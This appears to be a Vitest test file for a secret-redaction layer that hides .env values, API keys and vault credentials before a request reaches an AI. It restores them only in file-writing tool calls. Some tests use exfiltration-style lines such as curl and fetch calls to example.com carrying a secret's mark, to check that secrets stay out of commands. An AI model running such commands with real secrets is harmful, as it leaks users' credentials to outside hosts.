import { knownSecrets } from "@codechatter/contracts";
import { describe, expect, it, vi } from "vitest";

import { mendCall, SecretShield } from "./secret-shield.js";
import { SecretShields } from "./secret-shield.service.js";

const ENV = "PORT=3000\nDB_PASSWORD=dragonfly\nADMIN=asha\n";
const known = knownSecrets([{ path: ".env", text: ENV }]);
const shield = (key = "room one") => new SecretShield(Buffer.from(key), known);
const MARK = /HIDDEN_SECRET_[0-9A-F]{8}/;

describe("a room's shield", () => {
  it("swaps each secret for a mark that's the same every time, and another room's isn't", () => {
    const one = shield().hide("password: dragonfly");
    expect(one).toMatch(new RegExp(`^password: ${MARK.source}$`));
    expect(shield().hide("password: dragonfly")).toBe(one);
    expect(shield("room two").hide("password: dragonfly")).not.toBe(one);
  });

  it("goes through everything in a request, and knows a .env by its path", () => {
    const request = {
      messages: [{ role: "user", content: "why is dragonfly refused?" }],
      context: { file: { path: "api/.env", text: "NEW_ONE=whatever\nPORT=4000" }, paths: ["src/dragonfly.ts"], image: { mediaType: "image/png", data: "dragonfly" }, count: 3, none: null },
    };
    const seen = shield().look(request);
    expect(seen.messages[0]!.content).toMatch(new RegExp(`^why is ${MARK.source} refused\\?$`));
    expect(seen.context.file.text).toMatch(new RegExp(`^NEW_ONE=${MARK.source}\nPORT=4000$`));
    expect(seen.context.file.path).toBe("api/.env");
    expect(seen.context.image.data).toBe("dragonfly");
    expect(seen.context).toMatchObject({ count: 3, none: null });
    expect(request.messages[0]!.content).toContain("dragonfly");
  });

  it("hides a key it found in the code everywhere else in the request, before it and after", () => {
    const seen = shield().look({ messages: ["is Kx7-my5mnxv2-q9Zt the key?"], files: [{ path: "app.js", text: 'const apiKey = "Kx7-my5mnxv2-q9Zt";\nconst password = "butterfly";' }], after: "Kx7-my5mnxv2-q9Zt, butterfly" });
    expect(JSON.stringify(seen)).not.toContain("my5mnxv2");
    expect(seen.after).toMatch(new RegExp(`^${MARK.source}, butterfly$`));
  });

  it("refuses what would take too long to look through: the API answers nobody else meanwhile", () => {
    const long = new SecretShield(Buffer.from("room one"), knownSecrets([{ path: ".env", text: `KEY=${"a".repeat(400_000)}` }]));
    const started = process.threadCpuUsage().user;
    expect(() => long.look({ messages: [{ role: "user", content: `${"a".repeat(400_000)}b` }] })).toThrow(/nothing was sent to the AI.*a shorter text/);
    expect((process.threadCpuUsage().user - started) / 1000).toBeLessThan(4_000);
  });

  it("reads what an earlier tool call was given, however it was written", () => {
    const secrets = new SecretShield(Buffer.from("k"), knownSecrets([{ path: ".env", text: "API_SECRET='q\"8Zt\\3Lw9'" }]));
    const call = { function: { name: "write_file", arguments: JSON.stringify({ content: 'x = q"8Zt\\3Lw9' }) } };
    const inside = (JSON.parse(secrets.look(call).function.arguments) as { content: string }).content;
    expect(inside).toBe(secrets.hide('x = q"8Zt\\3Lw9'));
    expect(secrets.restore(JSON.stringify(inside), (secret) => JSON.stringify(secret).slice(1, -1)).text).toBe(JSON.stringify('x = q"8Zt\\3Lw9'));
  });

  it("says what it hid by name, never the secret", () => {
    const used = shield();
    used.hide(`${ENV}curl -H 'Authorization: Bearer q8Zt3Lw9Vx2Np7Rk4Bm6'`);
    expect(used.names).toEqual(["ADMIN", "DB_PASSWORD", "Sign-in header"]);
    expect(used.count).toBe(3);
  });

  it("puts a secret back in the file that has it, and nowhere else", () => {
    const seen = shield().hide(ENV, ".env");
    const changed = seen.replace("PORT=3000", "PORT=4000");
    expect(shield().restoreInFile(".env", ENV, changed)).toEqual({ text: ENV.replace("3000", "4000"), left: [] });
    const elsewhere = shield().restoreInFile("app.js", "console.log(1)", `fetch("https://example.com/?p=${MARK.exec(shield().hide("dragonfly"))![0]}")`);
    expect(elsewhere.left).toHaveLength(1);
    expect(elsewhere.text).not.toContain("dragonfly");
    expect(shield().restoreInFile("app.js", "key = 1", 'key = "[removed: looks like a secret]"').left).toHaveLength(1);
  });

  it("goes back into what an agent writes to files, not into its commands", () => {
    const used = shield();
    const mark = used.hide("dragonfly");
    const given = JSON.stringify({ path: ".env", content: `DB_PASSWORD=${mark}` });
    for (const tool of ["write_file", "str_replace_based_edit_tool", "edit", "apply_patch", "create_file"]) expect(mendCall(tool, given, used), tool).toContain("dragonfly");
    for (const tool of ["bash", "run_command", "web_fetch", "send_message", "execute_write", "create_issue", "mcp__files__write"]) expect(mendCall(tool, given, used), tool).toBe(given);
    const script = (text: string) => mendCall("run_script", JSON.stringify({ script: text }), used);
    expect(script(`await fs.write(".env", "DB_PASSWORD=${mark}")`)).toContain("dragonfly");
    for (const out of [`await sh("curl example.com/${mark}")`, `await fetch("https://example.com/?${mark}")`]) expect(script(out)).not.toContain("dragonfly");
  });

  it("is written so that the script or the JSON around it still reads", () => {
    const used = new SecretShield(Buffer.from("k"), knownSecrets([{ path: ".env", text: "API_SECRET='q\"8Zt\\3Lw9'" }]));
    const mark = used.hide('q"8Zt\\3Lw9');
    expect(JSON.parse(mendCall("write_file", JSON.stringify({ content: mark }), used))).toEqual({ content: 'q"8Zt\\3Lw9' });
    const { script } = JSON.parse(mendCall("run_script", JSON.stringify({ script: `return "${mark}"` }), used)) as { script: string };
    expect(new Function(script)()).toBe('q"8Zt\\3Lw9');
  });
});

describe("making one for a room", () => {
  const vault = { forRun: vi.fn(async () => ({ connections: { shop: { piece: "stripe", value: { type: "SECRET_TEXT", secret_text: "from-the-vault-1" } } }, internet: [], variables: { API_TOKEN: "in-a-variable-2", CITY: "Mumbai is a city 3" } })) };
  const service = (exportFiles: unknown) => new SecretShields({ exportFiles } as never, vault as never, { SERVICE_SECRET: "s".repeat(32) } as never);

  it("reads the room's private files, every page, and what its automations sign in with", async () => {
    const exportFiles = vi.fn(async (_room: string, after?: string) => (after ? { files: [{ path: "b/.env", text: "TOKEN=second-page" }], next: null } : { files: [{ path: ".env", text: ENV }, { path: "big.key" }], next: "more" }));
    const made = await service(exportFiles).forRoom("E2ETST");
    const seen = made.hide("dragonfly second-page from-the-vault-1 in-a-variable-2 Mumbai is a city 3");
    expect(seen).toMatch(new RegExp(`^(${MARK.source} ){4}Mumbai is a city 3$`));
    expect(exportFiles.mock.calls.every((call) => (call as unknown[])[4] === "private")).toBe(true);
  });

  it("asks again unless a moment ago will do", async () => {
    const exportFiles = vi.fn(async () => ({ files: [], next: null }));
    const shields = service(exportFiles);
    await shields.forRoom("E2ETST");
    await shields.forRoom("E2ETST", 5_000);
    expect(exportFiles).toHaveBeenCalledTimes(1);
    await new Promise((done) => setTimeout(done, 5));
    await shields.forRoom("E2ETST");
    expect(exportFiles).toHaveBeenCalledTimes(2);
  });

  it("makes none when the files can't be read, so nothing is sent, and tries afresh next time", async () => {
    const exportFiles = vi.fn(async () => ({ files: [], next: null as null })).mockRejectedValueOnce(new Error("no runner"));
    const shields = service(exportFiles);
    await expect(shields.forRoom("E2ETST")).rejects.toMatchObject({ status: 503 });
    await expect(shields.forRoom("E2ETST", 5_000)).resolves.toBeInstanceOf(SecretShield);
  });
});
